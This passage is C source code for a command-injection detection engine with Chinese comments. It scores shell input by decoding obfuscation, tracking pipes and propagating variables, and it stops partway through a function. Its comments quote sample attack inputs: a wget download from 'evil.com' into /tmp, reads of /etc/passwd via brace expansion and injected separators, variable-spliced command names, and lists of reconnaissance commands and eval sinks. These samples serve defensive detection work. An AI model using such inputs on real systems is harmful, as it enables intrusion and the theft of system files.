/*
 * cmdi_engine.c — V3 求值引擎：事件驱动打分与状态机（词法/文法在 cmdi_parser.c）
 *
 * 职责：消费解析器回调（简单命令/参数/重定向/分隔/子壳/保留字/赋值前缀/heredoc），
 *   维护命令单元状态并结算：包装器解包、脚本串递归、-enc 载荷解码递归、邻接链评分、
 *   作用域隔离误报抑制与引号逃逸重扫。
 *   词分类/敏感目标判定在 cmdi_classify.c，解码器在 cmdi_decode.c。
 *
 * 不含规则来源、不含 IO、不含 CLI；规则通过 cmdi_ruleset_t（已校验的只读 blob）只读访问。
 * 热路径零 malloc：状态全部在栈上（EvalState ~160B + 解析器栈帧 ~2.8KB；嵌套脚本递归上限 4）。
 */
#include <ctype.h>
#include <stdbool.h>
#include <stdint.h>
#include <string.h>

#include "cmdi_eval.h"
#include "cmdi_parser.h"

#define SCORE_MEDIUM 60
#define SCORE_HIGH   100
#define SCORE_CRIT   150


static void eval_stream(const cmdi_ruleset_t *rs, const char *s, size_t len,
                        cmdi_result_t *out, int depth, bool force_escaped, int decode_depth);
static void merge_sub_result(EvalState *st, const cmdi_result_t *sub,
                             const char *fallback, uint16_t fallback_len, const char *reason);

/* ==================== 置信度候选与单元结算 ==================== */
static void raise_candidate(EvalState *st, uint16_t score, const char *reason,
                            const char *cmd, uint16_t cmd_len, uint8_t cat) {
    cmdi_result_t *o = st->out;
    if (score <= o->score) return;
    o->score = score;
    o->reason = reason;
    o->matched_category = cat;
    if (cmd && cmd_len) {
        uint16_t n = cmd_len < sizeof(o->matched_cmd) - 1 ? cmd_len : (uint16_t)(sizeof(o->matched_cmd) - 1);
        memcpy(o->matched_cmd, cmd, n);
        o->matched_cmd[n] = '\0';
    } else {
        o->matched_cmd[0] = '\0';
    }
}

static bool slot_name_is(const EvalState *st, const CmdiSlot *slot, const char *name) {
    size_t nl = strlen(name);
    if (slot->str_len != nl) return false;
    const char *p = cmdi_pool(st->rs) + slot->str_off;
    return memcmp(p, name, nl) == 0;
}

/* ==================== 流式语义事实层（V4） ==================== */
/* 命令级定长摘要：能力位图 + 实参事实位图 + 上下文，全部在栈上，不建 AST、不分配。 */
static inline uint16_t fact_of_arg(const char *w, uint16_t len, uint8_t at) {
    switch (at) {
        case ARG_URL_IP:   return (uint16_t)(FACT_URL | (url_has_exec_ext(w, len) ? FACT_URL_EXEC : 0));
        case ARG_PATH_SYS: return FACT_PATH_SYS;
        case ARG_PATH_TMP: return FACT_PATH_TMP;
        case ARG_OPT_EXEC: return FACT_SCRIPT_OPT;
        case ARG_VAR_EXP:  return FACT_VAR;
        case ARG_GLOB:     return FACT_GLOB;
        default:           return 0;
    }
}

/* 语义事实组合：单命令内多实参协同（max_tier 只取最高单档，无法表达“同时具备”的转移链）。
 * 典型：wget http://evil.com/x -O /tmp/x（外联下载 + 落地临时目录）单独各档不足，协同即高危。 */
static uint16_t semantic_chain_score(const EvalState *st, const char **reason) {
    if ((st->cmd_caps & CAP_NET_DL) && (st->arg_facts & FACT_URL)) {
        if (st->arg_facts & FACT_PATH_TMP) {
            if (st->arg_facts & FACT_URL_EXEC) {
                *reason = "SEMANTIC_DOWNLOAD_EXEC_LAND";
                return 125;
            }
            *reason = "SEMANTIC_DOWNLOAD_LAND";
            return 110;
        }
        if (st->arg_facts & FACT_PATH_SYS) {
            *reason = "SEMANTIC_DOWNLOAD_SYS_TARGET";
            return 120;
        }
    }
    return 0;
}

/* 栈上短变量常量表：仅保存纯字面量赋值（NAME=val），供后续 $NAME 常量传播 */
static void var_store(EvalState *st, const char *text, uint16_t len) {
    if (len < 3 || len >= CMDI_WBUF) return;
    uint16_t eq = 0;
    while (eq < len && text[eq] != '=') eq++;
    if (eq < 1 || eq > CMDI_VAR_NAME_MAX - 1 || eq + 1 >= len) return;
    if (!(isalpha((unsigned char)text[0]) || text[0] == '_')) return;
    for (uint16_t k = 1; k < eq; k++) {
        unsigned char c = (unsigned char)text[k];
        if (!(isalnum(c) || c == '_')) return;
    }
    uint16_t vlen = (uint16_t)(len - eq - 1);
    if (vlen < 1 || vlen > CMDI_VAR_VAL_MAX - 1) return;
    for (uint16_t k = 0; k < vlen; k++) {
        unsigned char c = (unsigned char)(text[eq + 1 + k]);
        if (c <= 0x20 || c == 0x7F || c == ';' || c == '|' || c == '&' || c == '$' ||
            c == '`' || c == '(' || c == ')' || c == '<' || c == '>' || c == '"' ||
            c == '\'' || c == '\\') return;
    }
    int slot = -1;
    for (uint8_t i = 0; i < st->var_cnt; i++)
        if (st->vars[i].nlen == eq && memcmp(st->vars[i].name, text, eq) == 0) { slot = i; break; }
    if (slot < 0) {
        if (st->var_cnt < CMDI_VAR_SLOTS) slot = st->var_cnt++;
        else { slot = st->var_next; st->var_next = (uint8_t)((st->var_next + 1) % CMDI_VAR_SLOTS); }
    }
    memcpy(st->vars[slot].name, text, eq);
    st->vars[slot].nlen = (uint8_t)eq;
    memcpy(st->vars[slot].val, text + eq + 1, vlen);
    st->vars[slot].vlen = (uint8_t)vlen;
}

/* 词内 $NAME / ${NAME} 常量替换：所有可解析引用替换为赋值字面量，任一不可解析则保持原词。 */
static bool var_expand(const EvalState *st, const char *w, uint16_t len, uint16_t flags,
                       char *out, size_t cap, size_t *out_len) {
    if (st->var_cnt == 0 || !(flags & CMP_WF_VAR) || (flags & CMP_WF_SQUOTE)) return false;
    size_t n = 0, i = 0;
    bool changed = false;
    while (i < len) {
        if (w[i] == '$' && i + 1 < len) {
            size_t ns = 0, ne = 0;
            bool braced = false;
            if (w[i + 1] == '{') { braced = true; ns = i + 2; ne = ns; }
            else if (isalpha((unsigned char)w[i + 1]) || w[i + 1] == '_') { ns = i + 1; ne = ns; }
            if (ns) {
                size_t lim = ns + CMDI_VAR_NAME_MAX - 1;
                if (braced) {
                    while (ne < len && w[ne] != '}' && ne < lim) ne++;
                } else {
                    while (ne < len && ne < lim &&
                           (isalnum((unsigned char)w[ne]) || w[ne] == '_')) ne++;
                }
                size_t nlen = ne - ns;
                const char *val = NULL;
                size_t vl = 0;
                for (uint8_t k = 0; nlen > 0 && k < st->var_cnt; k++) {
                    if (st->vars[k].nlen == nlen && memcmp(st->vars[k].name, w + ns, nlen) == 0) {
                        val = st->vars[k].val; vl = st->vars[k].vlen; break;
                    }
                }
                if (val && (!braced || (ne < len && w[ne] == '}'))) {
                    if (n + vl >= cap) return false;
                    memcpy(out + n, val, vl);
                    n += vl;
                    changed = true;
                    i = braced ? ne + 1 : ne;
                    continue;
                }
            }
        }
        if (n + 1 >= cap) return false;
        out[n++] = w[i++];
    }
    if (!changed) return false;
    out[n] = '\0';
    *out_len = n;
    return true;
}

/* ==================== 管道字面量生产与解码（V3.5 语义事实层 + V3.5.1 扩展） ==================== */
static void pipe_lit_put(EvalState *st, const char *s, uint16_t len, bool esc) {
    char tmp[CMDI_WBUF];
    if (esc && len) {
        size_t dl = unescape_simple(s, len, tmp, sizeof tmp);
        s = tmp;
        len = (uint16_t)dl;
    }
    if (len == 0 || (size_t)st->pipe_out_len + len >= sizeof st->pipe_lit) return;
    memcpy(st->pipe_lit + st->pipe_out_len, s, len);
    st->pipe_out_len = (uint16_t)(st->pipe_out_len + len);
}

/* echo 选项词（-n/-e/-E 及其组合 -ne/-en…）：不进入管道内容 */
static bool echo_opt_word(const char *w, uint16_t len) {
    if (len < 2 || w[0] != '-' || w[1] == '-') return false;
    for (uint16_t i = 1; i < len; i++)
        if (w[i] != 'n' && w[i] != 'e' && w[i] != 'E') return false;
    return true;
}

/* printf 格式串：输出游标前字面量（%% 还原为 %，其余按转义渲染），停在下一个转换符前返回 true */
static bool printf_literal(EvalState *st) {
    uint16_t i = st->pfmt_pos, seg = i;
    while (i < st->pfmt_len) {
        if (st->pfmt[i] != '%') { i++; continue; }
        if (i + 1 < st->pfmt_len && st->pfmt[i + 1] == '%') {
            pipe_lit_put(st, st->pfmt + seg, (uint16_t)(i - seg), true);
            pipe_lit_put(st, "%", 1, false);
            i = (uint16_t)(i + 2);
            seg = i;
            continue;
        }
        pipe_lit_put(st, st->pfmt + seg, (uint16_t)(i - seg), true);
        st->pfmt_pos = (uint8_t)i;
        return true;
    }
    pipe_lit_put(st, st->pfmt + seg, (uint16_t)(i - seg), true);
    st->pfmt_pos = (uint8_t)i;
    return false;
}

/* 跳过当前转换规格（%[-+ #0][宽度][.精度][长度]<conv>）；返回 true 表示 %b（参数需反转义） */
static bool printf_conv(EvalState *st) {
    uint16_t i = st->pfmt_pos;
    bool esc = false;
    if (i < st->pfmt_len && st->pfmt[i] == '%') i++;
    while (i < st->pfmt_len && memchr("-+ #0", st->pfmt[i], 5)) i++;
    while (i < st->pfmt_len && st->pfmt[i] >= '0' && st->pfmt[i] <= '9') i++;
    if (i < st->pfmt_len && st->pfmt[i] == '.') {
        i++;
        while (i < st->pfmt_len && st->pfmt[i] >= '0' && st->pfmt[i] <= '9') i++;
    }
    while (i < st->pfmt_len && (st->pfmt[i] == 'l' || st->pfmt[i] == 'h' || st->pfmt[i] == 'L')) i++;
    if (i < st->pfmt_len) {
        esc = (st->pfmt[i] == 'b');
        i++;
    }
    st->pfmt_pos = (uint8_t)i;
    return esc;
}

/* printf 实参：填充下一个转换符（格式用尽则回绕重用格式；无转换符的格式忽略多余实参） */
static void printf_arg(EvalState *st, const char *w, uint16_t len) {
    if (!st->pfmt_on || st->pfmt_len == 0) return;
    if (st->pfmt_pos >= st->pfmt_len) st->pfmt_pos = 0;
    bool at_conv = (st->pfmt[st->pfmt_pos] == '%') || printf_literal(st);
    if (at_conv) pipe_lit_put(st, w, len, printf_conv(st));
}

/* printf 收尾：缺省参数按空串跳过剩余转换符，输出余下字面量 */
static void printf_flush(EvalState *st) {
    if (!st->pfmt_on) return;
    while (printf_literal(st)) printf_conv(st);
    st->pfmt_on = false;
    st->pfmt_len = 0;
    st->pfmt_pos = 0;
}

/* echo/printf 字面量累积到管道输出缓冲 */
static void pipe_append(EvalState *st, const char *w, uint16_t len) {
    if (!st->cur_producer || len == 0) return;
    if (len > 1 && w[0] == '-') { /* printf 选项（-v / --）与 echo 选项簇 */
        if (st->cur_printf ? (len == 2 && w[1] == '-') : echo_opt_word(w, len)) return;
    }
    if (st->cur_printf) {
        if (!st->pfmt_set) {
            st->pfmt_set = true;
            if (len < sizeof st->pfmt) {
                memcpy(st->pfmt, w, len);
                st->pfmt_len = (uint8_t)len;
                st->pfmt_pos = 0;
                st->pfmt_on = true;
                if (!printf_literal(st)) st->pfmt_on = false; /* 无转换符：整段即输出 */
            } else {
                pipe_lit_put(st, w, len, true);
            }
        } else {
            printf_arg(st, w, len);
        }
        return;
    }
    if (st->pipe_out_len) pipe_lit_put(st, " ", 1, false);
    pipe_lit_put(st, w, len, false);
}

/* 解码器实参识别：base64/xxd/openssl 开关、文件入参排除、解释器内联解码脚本 */
static void decoder_note_arg(EvalState *st, const char *w, uint16_t len) {
    if (len == 0 || st->dec_cmd == DEC_CMD_NONE) return;
    if (st->dec_expect_val) { st->dec_expect_val = false; return; }
    if (st->dec_cmd == DEC_CMD_INTERP) {
        if (st->pipe_dec == PIPE_DEC_NONE && len >= 12 && inline_b64_hint(w, len))
            st->pipe_dec = PIPE_DEC_B64;
        return;
    }
    if (w[0] != '-' || len == 1) { /* 非选项实参：解码器的文件入参（不读管道 stdin） */
        if (st->dec_cmd == DEC_CMD_OPENSSL) {
            if (len == 6 && cmdi_ci_eq(w, "base64", 6)) st->openssl_flags |= 2;
        } else {
            st->dec_file_in = true;
        }
        return;
    }
    if (st->dec_cmd == DEC_CMD_OPENSSL && len == 3 && cmdi_ci_eq(w, "-in", 3)) {
        st->dec_file_in = true; st->dec_expect_val = true; return; /* -in 文件输入：不读管道 */
    }
    if (st->pipe_dec != PIPE_DEC_NONE || (len == 2 && w[1] == '-')) return; /* 已确认或 "--" */
    switch (st->dec_cmd) {
    case DEC_CMD_BASE64:
        if (w[1] == '-') {
            if (len == 8 && cmdi_ci_eq(w, "--decode", 8)) st->pipe_dec = PIPE_DEC_B64;
            else if (len == 6 && cmdi_ci_eq(w, "--wrap", 6)) st->dec_expect_val = true;
        } else if (len == 2 && w[1] == 'w') {
            st->dec_expect_val = true;
        } else {
            for (uint16_t k = 1; k < len; k++)
                if (w[k] == 'd' || w[k] == 'D') { st->pipe_dec = PIPE_DEC_B64; break; }
        }
        break;
    case DEC_CMD_XXD:
        for (uint16_t k = 1; k < len; k++) {
            char c = w[k];
            if (c == 'r') st->pipe_dec = PIPE_DEC_HEX;
            else if (c == 'c' || c == 'g' || c == 'l' || c == 's' || c == 'o' || c == 'n') {
                if (k == (uint16_t)(len - 1)) st->dec_expect_val = true; /* 取下一词为值 */
                break;
            }
        }
        break;
    case DEC_CMD_OPENSSL:
        if (len == 2 && (w[1] == 'd' || w[1] == 'D')) st->openssl_flags |= 1;
        else if (len == 2 && (w[1] == 'a' || w[1] == 'A')) st->openssl_flags |= 2;
        else if (len == 8 && cmdi_ci_eq(w, "-decrypt", 8)) st->openssl_flags |= 1;
        else if (len == 7 && cmdi_ci_eq(w, "-base64", 7)) st->openssl_flags |= 2;
        else if (len == 3 && cmdi_ci_eq(w, "-in", 3)) { st->dec_file_in = true; st->dec_expect_val = true; }
        else if (len == 4 && cmdi_ci_eq(w, "-out", 4)) st->dec_expect_val = true;
        if ((st->openssl_flags & 3u) == 3u) st->pipe_dec = PIPE_DEC_B64;
        break;
    default: break;
    }
}

/* 管道字面量效应：解码器把上游字面量解码后传给下游；解释器把管道字面量当脚本递归求值 */
static void pipe_unit_effect(EvalState *st) {
    if (st->cur_producer) { printf_flush(st); return; }
    if (st->pipe_dec != PIPE_DEC_NONE && !st->dec_file_in && st->pipe_in_len > 0) {
        char tmp[CMDI_WBUF];
        size_t dl = 0;
        if (st->pipe_dec == PIPE_DEC_B64)
            dl = b64_decode_text(st->pipe_lit, st->pipe_in_len, tmp, sizeof tmp);
        else if (st->pipe_dec == PIPE_DEC_HEX)
            dl = hex_decode_text(st->pipe_lit, st->pipe_in_len, tmp, sizeof tmp);
        if (dl > 0 && dl < sizeof st->pipe_lit) {
            memcpy(st->pipe_lit, tmp, dl);
            st->pipe_out_len = (uint16_t)dl;
            st->syntax |= (st->pipe_dec == PIPE_DEC_HEX) ? CMDI_SYN_HEX_DECODE : CMDI_SYN_BASE64;
        } else {
            st->pipe_out_len = 0;
        }
        return;
    }
    st->pipe_out_len = 0;
    if (st->cur_cat == CAT_EXEC_INTERP && st->pipe_in_len > 0 && !st->cur_has_script &&
        st->depth < CMDI_MAX_NEST_DEPTH) {
        cmdi_result_t sub;
        eval_stream(st->rs, st->pipe_lit, st->pipe_in_len, &sub, st->depth + 1, true, st->decode_depth);
        if (sub.score >= 60) merge_sub_result(st, &sub, st->pipe_lit, st->pipe_in_len, "PIPE_LITERAL_SCRIPT");
    }
}

/* 每条命令的流式语义状态复位（开始结算/进入未知命令分支时调用） */
static void reset_flow(EvalState *st) {
    st->cur_producer = st->cur_printf = st->cur_has_script = false;
    st->dec_cmd = DEC_CMD_NONE;
    st->pipe_dec = PIPE_DEC_NONE;
    st->openssl_flags = 0;
    st->dec_file_in = st->dec_expect_val = false;
    st->pfmt_set = st->pfmt_on = false;
    st->pfmt_len = st->pfmt_pos = 0;
}

/* 首参即脚本串的命令（eval / iex / awk 家族 + 代码执行原语名称表） */
static bool expects_script_first_arg(const EvalState *st, const CmdiSlot *slot) {
    static const char *const NAMES[] = {"eval", "iex", "invoke-expression",
                                        "awk", "gawk", "mawk", "nawk"};
    for (size_t i = 0; i < sizeof(NAMES) / sizeof(NAMES[0]); i++)
        if (slot_name_is(st, slot, NAMES[i])) return true;
    for (size_t i = 0; i < CMDI_EXEC_SINK_COUNT; i++)
        if (slot_name_is(st, slot, CMDI_EXEC_SINKS[i].name)) return true;
    return false;
}

static bool is_powershell(const EvalState *st, const CmdiSlot *slot) {
    return slot_name_is(st, slot, "powershell") || slot_name_is(st, slot, "pwsh");
}

/* 整段输入即单条裸命令时可免除独立折扣的短侦察命令：token 本身几乎不可能是自然语言/配置值
 * （js/sh/php/node/ps 等同时是语言名或常见缩写的命令不在此列，避免 JSON 配置值误报）。 */
static bool bare_cmd_exempt(const EvalState *st, const CmdiSlot *slot) {
    static const char *const NAMES[] = {"id", "whoami", "uname", "printenv"};
    for (size_t i = 0; i < sizeof NAMES / sizeof NAMES[0]; i++)
        if (slot_name_is(st, slot, NAMES[i])) return true;
    return false;
}

static void start_unit(EvalState *st, const CmdiSlot *slot, bool force_escaped, bool name_obf) {
    st->cur_cmd = slot;
    st->cur_unknown = false;
    st->unk_name_ok = false;
    st->unk_tier = 0;
    st->unk_script_next = false;
    st->unk_name_len = 0;
    st->cur_cat = slot->category;
    st->var_cmd = false;
    st->glob_cmd = false;
    st->cmd_caps = caps_of_cat(slot->category);
    st->arg_facts = 0;
    reset_flow(st);
    st->cur_producer = slot_name_is(st, slot, "echo") || (st->cur_printf = slot_name_is(st, slot, "printf"));
    if (slot_name_is(st, slot, "base64")) st->dec_cmd = DEC_CMD_BASE64;
    else if (slot_name_is(st, slot, "xxd")) st->dec_cmd = DEC_CMD_XXD;
    else if (slot_name_is(st, slot, "openssl")) st->dec_cmd = DEC_CMD_OPENSSL;
    else if (slot->category == CAT_EXEC_INTERP) st->dec_cmd = DEC_CMD_INTERP;
    st->pipe_out_len = 0;
    uint16_t base = slot->base_score;
    /* 命令名经引号拆分/转义/解码/变量拼接还原 → 本身即混淆证据，不再套用首命令折扣；
     * 整段输入就是单条裸侦察命令（id/whoami/uname/printenv 且基础分≥60）时同样不折扣：
     * 参数值整体等于该命令即完整命令串，不是自然语言里引用的命令词。 */
    if (!name_obf && !st->escaped && !force_escaped &&
        !(st->sole_input && base >= SCORE_MEDIUM && bare_cmd_exempt(st, slot)))
        base = (uint16_t)(base / CMDI_STANDALONE_DIV);
    st->cur_base = base;
    st->max_tier = 0;
    for (uint8_t k = 0; k < st->pending_arg_cnt; k++) {
        uint8_t tier = (uint8_t)((slot->arg_2bit >> (st->pending_arg_types[k] * 2)) & 0x3u);
        if (tier > st->max_tier) st->max_tier = tier;
    }
    if (st->pending_tier_floor > st->max_tier) st->max_tier = st->pending_tier_floor;
    st->pending_arg_cnt = 0;
    st->pending_tier_floor = 0;
    st->pending_script = expects_script_first_arg(st, slot);
    st->pending_decode = false;
}

static void flush_unit(EvalState *st) {
    if (st->cur_cmd) {
        uint16_t unit = st->cur_base;
        unit = (uint16_t)(unit + st->hdr->weight_lut[st->max_tier & 3u]);
        uint16_t adj = 0;
        if (st->prev_cat != CAT_NONE && st->cur_cat != CAT_NONE)
            adj = st->hdr->adj_matrix[st->prev_cat][st->cur_cat];
        unit = (uint16_t)(unit + adj);
        /* 命令替换上下文：输入中出现 $()/`cmd` 本身就是明确的执行意图，
         * 低基础分命令（ping/touch/nslookup…）在替换内提升到可拦截区间 */
        if (st->sub_depth > 0) unit = (uint16_t)(unit + 30);
        const char *name = cmdi_pool(st->rs) + st->cur_cmd->str_off;
        raise_candidate(st, unit, adj ? "ADJACENCY_CHAIN_MATCH" : "CMD_ARG_MATRIX_MATCH",
                        name, st->cur_cmd->str_len, st->cur_cat);
        /* 语义事实组合（单命令多实参协同 / 外联下载 + 落地路径） */
        const char *sem_reason = NULL;
        uint16_t sem = semantic_chain_score(st, &sem_reason);
        if (sem) raise_candidate(st, sem, sem_reason, name, st->cur_cmd->str_len, st->cur_cat);
        /* 管道字面量：解码 / 解释器执行上游输出 */
        pipe_unit_effect(st);
        /* 透传类（echo/true/:）不覆盖 prev_cat，防止中间跳板断链 */
        if (st->cur_cat != CAT_NONE && st->cur_cat != CAT_PASSTHROUGH) st->prev_cat = st->cur_cat;
        st->cur_cmd = NULL;
        st->cur_base = 0;
        st->max_tier = 0;
        st->pending_script = false;
        st->pending_decode = false;
    } else if (st->cur_unknown) {
        /* 规则表外命令：在已执行上下文（分隔符后 / 命令替换内 / 嵌套脚本）中携带敏感实参
         * （系统路径 / URL / 临时可写路径）才达到告警档；孤立首命令只记 LOW 级弱证据。
         * 纯普通词实参（foo bar）不加分，避免自然语言误报。 */
        if (st->unk_tier > 0) {
            uint16_t s;
            if (st->escaped || st->sub_depth > 0 || st->glob_cmd) {
                s = (uint16_t)(20u + st->hdr->weight_lut[st->unk_tier & 3u]);
                raise_candidate(st, s, "UNKNOWN_CMD_SENSITIVE_ARG", st->unk_name, st->unk_name_len, CAT_NONE);
            } else {
                s = (uint16_t)((st->hdr->weight_lut[st->unk_tier & 3u] * 5u) / 8u);
                raise_candidate(st, s, "UNKNOWN_CMD_STANDALONE_ARG", st->unk_name, st->unk_name_len, CAT_NONE);
            }
            st->syntax |= CMDI_SYN_UNKNOWN_CMD;
        }
        st->cur_unknown = false;
        st->unk_name_ok = false;
        st->unk_tier = 0;
        st->unk_script_next = false;
        st->unk_name_len = 0;
        st->pipe_out_len = 0;
    } else if (st->pending_arg_cnt > 0 || st->pending_tier_floor > 0) {
        /* 只有重定向目标、没有命令：仅当目标是敏感路径（/etc、/proc、/bin…）才计分；
         * 单独 `<https://…>`（浏览器报告头）或 `> /tmp/x` 不足以判为命令注入 */
        bool sensitive = false;
        uint8_t tier = 0;
        for (uint8_t k = 0; k < st->pending_arg_cnt; k++) {
            uint8_t at = st->pending_arg_types[k];
            if (at == ARG_PATH_SYS) { sensitive = true; tier = 3; }
            else if (!sensitive) {
                uint8_t t = (at == ARG_URL_IP || at == ARG_VAR_EXP) ? 2 : (at == ARG_GLOB) ? 1 : 0;
                if (t > tier) tier = t;
            }
        }
        if (sensitive) {
            uint16_t s = (uint16_t)(CMDI_PARAM_REDIR_BASE(st->hdr) + st->hdr->weight_lut[tier & 3u]);
            raise_candidate(st, s, "REDIRECT_SENSITIVE_PATH", NULL, 0, CAT_NONE);
        }
    }
    st->pending_arg_cnt = 0;
    st->pending_tier_floor = 0;
    st->pending_script = false;
    st->pending_decode = false;
    st->var_cmd = false;
    st->glob_cmd = false;
    st->cur_unknown = false;
    st->unk_name_ok = false;
    st->unk_tier = 0;
    st->unk_script_next = false;
    st->unk_name_len = 0;
    st->arg_facts = 0;
    st->cmd_caps = 0;
    reset_flow(st);
}

/* ==================== 花括号展开命令 ==================== */
static bool handle_brace_cmd(EvalState *st, const char *w, uint16_t len) {
    /* {cat,/etc/passwd} 花括号展开：首元素查命令表，其余按参数定级 */
    if (len < 3 || w[0] != '{' || w[len - 1] != '}') return false;
    uint16_t e = 1;
    while (e < len - 1 && w[e] != ',') e++;
    if (e >= len - 1) return false;

    char norm[64]; size_t nl = 0;
    if (!normalize_cmd(w + 1, (uint16_t)(e - 1), norm, sizeof norm, &nl)) return false;
    const CmdiSlot *slot = cmdi_rs_lookup(st->rs, norm, nl);
    if (!slot) return false;

    st->global_obf |= OBF_BRACE_EXPAND;
    start_unit(st, slot, true, true);

    uint16_t p = (uint16_t)(e + 1);
    while (p < len - 1) {
        uint16_t q = p;
        while (q < len - 1 && w[q] != ',') q++;
        if (q > p) {
            uint8_t at = classify_arg(w + p, (uint16_t)(q - p), 0);
            st->arg_facts |= fact_of_arg(w + p, (uint16_t)(q - p), at);
            uint8_t tier = tier_of(st->cur_cmd, at);
            if (tier > st->max_tier) st->max_tier = tier;
        }
        p = (uint16_t)(q + 1);
    }
    return true;
}

/* 合并递归子结果（嵌套脚本串 / -enc 解码载荷）：按当前命令类别邻接加分后上报 */
static void merge_sub_result(EvalState *st, const cmdi_result_t *sub,
                             const char *fallback, uint16_t fallback_len, const char *reason) {
    if (sub->score == 0) return;
    uint16_t combined = (uint16_t)(sub->score +
        st->hdr->adj_matrix[st->cur_cat][sub->matched_category]);
    uint16_t namelen = sub->matched_cmd[0] ? (uint16_t)strlen(sub->matched_cmd) : fallback_len;
    const char *name = sub->matched_cmd[0] ? sub->matched_cmd : fallback;
    raise_candidate(st, combined, reason, name, namelen, sub->matched_category);
    st->out->obfusc |= sub->obfusc;
    st->syntax |= sub->syntax;
}

/* 引号内嵌 shell 片段：JSON/数组字符串里携带 "; cat /etc/passwd;"、`id` 等（外层引号在真实
 * shell 中会抑制执行，但在 API JSON/表单参数里常原样落入 shell，商业 WAF 同样会检出）。
 * 仅对含分隔符/替换语法且位于引号内的词递归求值，子结果达告警档才合并上报。 */
static void try_quoted_shell_fragment(EvalState *st, const char *w, uint16_t len, bool quoted) {
    if (!quoted || len < 4 || st->depth >= CMDI_MAX_NEST_DEPTH) return;
    bool sep_like = false;
    for (uint16_t k = 0; k < len; k++) {
        char ch = w[k];
        if (ch == ';' || ch == '`' || ch == '|' || (ch == '$' && k + 1 < len && w[k + 1] == '(')) {
            sep_like = true;
            break;
        }
    }
    if (!sep_like) return;
    cmdi_result_t sub;
    eval_stream(st->rs, w, len, &sub, st->depth + 1, true, st->decode_depth);
    if (sub.score >= 60) merge_sub_result(st, &sub, w, len, "QUOTED_SHELL_STRING");
}


/* ==================== 运行期转义构造还原 ==================== */
/* 运行期构造还原：参数含反斜杠转义时解码，若解码文本构成可执行命令串（嵌套求值 >=60）则合并上报。
 * 仅在解码后确实命中才计入（纯 "\x63\x61\x74" 无实参不达阈值，不产生告警）。 */
static void eval_escaped_construct(EvalState *st, const char *w, uint16_t len) {
    if (len < 5 || len > CMDI_WBUF - 1 || st->depth >= CMDI_MAX_NEST_DEPTH) return;
    if (!memchr(w, '\\', len)) return;
    char dec[CMDI_WBUF];
    size_t dl = decode_backslash_escapes(w, len, dec, sizeof dec);
    if (dl < 4) return;
    cmdi_result_t sub;
    eval_stream(st->rs, dec, dl, &sub, st->depth + 1, true, st->decode_depth);
    if (sub.score >= 60) {
        st->syntax |= CMDI_SYN_ESCAPE_DECODE;
        merge_sub_result(st, &sub, dec, (uint16_t)dl, "ESCAPE_DECODED_COMMAND");
    }
}

/* ==================== 语义求值（解析器回调实现） ==================== */
static void eval_cmd_word(EvalState *st, const char *w, uint16_t len, uint16_t flags,
                          uint8_t wobf, bool isvar, const char *raw, uint16_t rawlen) {
    st->var_cmd = false;
    /* 变量常量传播：a=c; b=at; $a$b → cat（命令名还原，记为变量拼接混淆） */
    if (flags & CMP_WF_VAR) {
        char vb[CMDI_WBUF]; size_t vl = 0;
        const char *src = (raw && rawlen) ? raw : w;
        uint16_t slen = (raw && rawlen) ? rawlen : len;
        if (var_expand(st, src, slen, flags, vb, sizeof vb, &vl)) {
            st->syntax |= CMDI_SYN_VAR_EXPAND;
            eval_cmd_word(st, vb, (uint16_t)vl,
                          (uint16_t)(flags & ~(CMP_WF_VAR | CMP_WF_VAR_ONLY)),
                          wobf, true, NULL, 0);
            return;
        }
    }
    if (len == 0) {
        if (flags & CMP_WF_VAR) st->var_cmd = true; /* $CMD / %COMSPEC% 等：等参数证据 */
        return;
    }
    if (handle_brace_cmd(st, w, len)) return;
    if (len == 1 && (w[0] == '{' || w[0] == '}') &&
        !(flags & (CMP_WF_DQUOTE | CMP_WF_SQUOTE))) return;

    /* 命令位上的带引号内嵌 shell 片段（如 JSON 中 `,"; cat /etc/passwd;"` 被粘连成词） */
    try_quoted_shell_fragment(st, w, len,
                              (flags & (CMP_WF_DQUOTE | CMP_WF_SQUOTE | CMP_WF_QSPLIT)) != 0);

    const uint32_t feat = st->hdr->feat_flags;
    if ((flags & CMP_WF_WINVAR) && (feat & CMDI_FEAT_WIN_VAR)) st->syntax |= CMDI_SYN_WIN_VAR;

    /* 变量拼接 / ANSI 解码后的命令名还原（由特征开关控制） */
    bool splice = isvar && (flags & CMP_WF_ANSI_C) == 0;
    bool ansi   = (flags & CMP_WF_ANSI_C) != 0;
    bool allow_resolve = true;
    if (splice && !(feat & CMDI_FEAT_VAR_SPLICE)) allow_resolve = false;
    if (ansi && !(feat & CMDI_FEAT_ANSI_DECODE)) allow_resolve = false;

    if (allow_resolve) {
        char norm[64]; size_t nl = 0;
        if (normalize_cmd(w, len, norm, sizeof norm, &nl)) {
            const char *key = norm;
            size_t keylen = nl;
            if (nl > 5 && memcmp(norm, "mkfs.", 5) == 0) { key = "mkfs"; keylen = 4; }
            CmdiSlot *slot = (CmdiSlot *)cmdi_rs_lookup(st->rs, key, keylen);
            /* 代码/模板表达式中的方法式调用：`[33:system('...')]`、`obj.popen('...')`，
             * 取末尾函数名为准（仅限代码执行原语白名单，避免把普通带前缀文本当命令） */
            if (!slot) {
                for (size_t f = 0; f < CMDI_EXEC_SINK_COUNT; f++) {
                    const char *fn = CMDI_EXEC_SINKS[f].name;
                    size_t fl = strlen(fn);
                    if (nl > fl && memcmp(norm + nl - fl, fn, fl) == 0) {
                        char prev = norm[nl - fl - 1];
                        if (prev == ':' || prev == '.' || prev == '=' || prev == '(') {
                            slot = (CmdiSlot *)cmdi_rs_lookup(st->rs, fn, fl);
                            if (slot) break;
                        }
                    }
                }
            }
            if (slot) {
                bool name_obf = false;
                if (ansi) { name_obf = true; st->syntax |= CMDI_SYN_ANSI_DECODE; }
                else if (splice) { name_obf = true; st->syntax |= CMDI_SYN_VAR_SPLICE; }
                if (flags & (CMP_WF_QSPLIT | CMP_WF_ESCAPE | CMP_WF_LINE_CONT)) name_obf = true;
                start_unit(st, slot, false, name_obf);
                return;
            }
        }
    }

    /* 未知命令：仅强混淆证据下加分（阈值来自规则包头 syntax_params），
     * 但代码执行原语的方法式调用（io.popen / os.system）不看混淆证据。 */
    if (is_code_exec_sink(w, len))
        raise_candidate(st, 70, "CODE_EXEC_SINK", w, len, CAT_EXEC_INTERP);
    if (st->escaped) {
        /* 强混淆证据：ANSI-C 解码、>=2 处引号拼接、或 >=2 个转义序列；
         * 单个转义/引号（\left、gui'ze 这类自然文本）不足以判为未知命令混淆 */
        bool strong = (wobf & OBF_ANSI_C) != 0 ||
                      ((wobf & OBF_QUOTE_SPLIT) != 0 && (flags & CMP_WF_QSPLIT2) != 0);
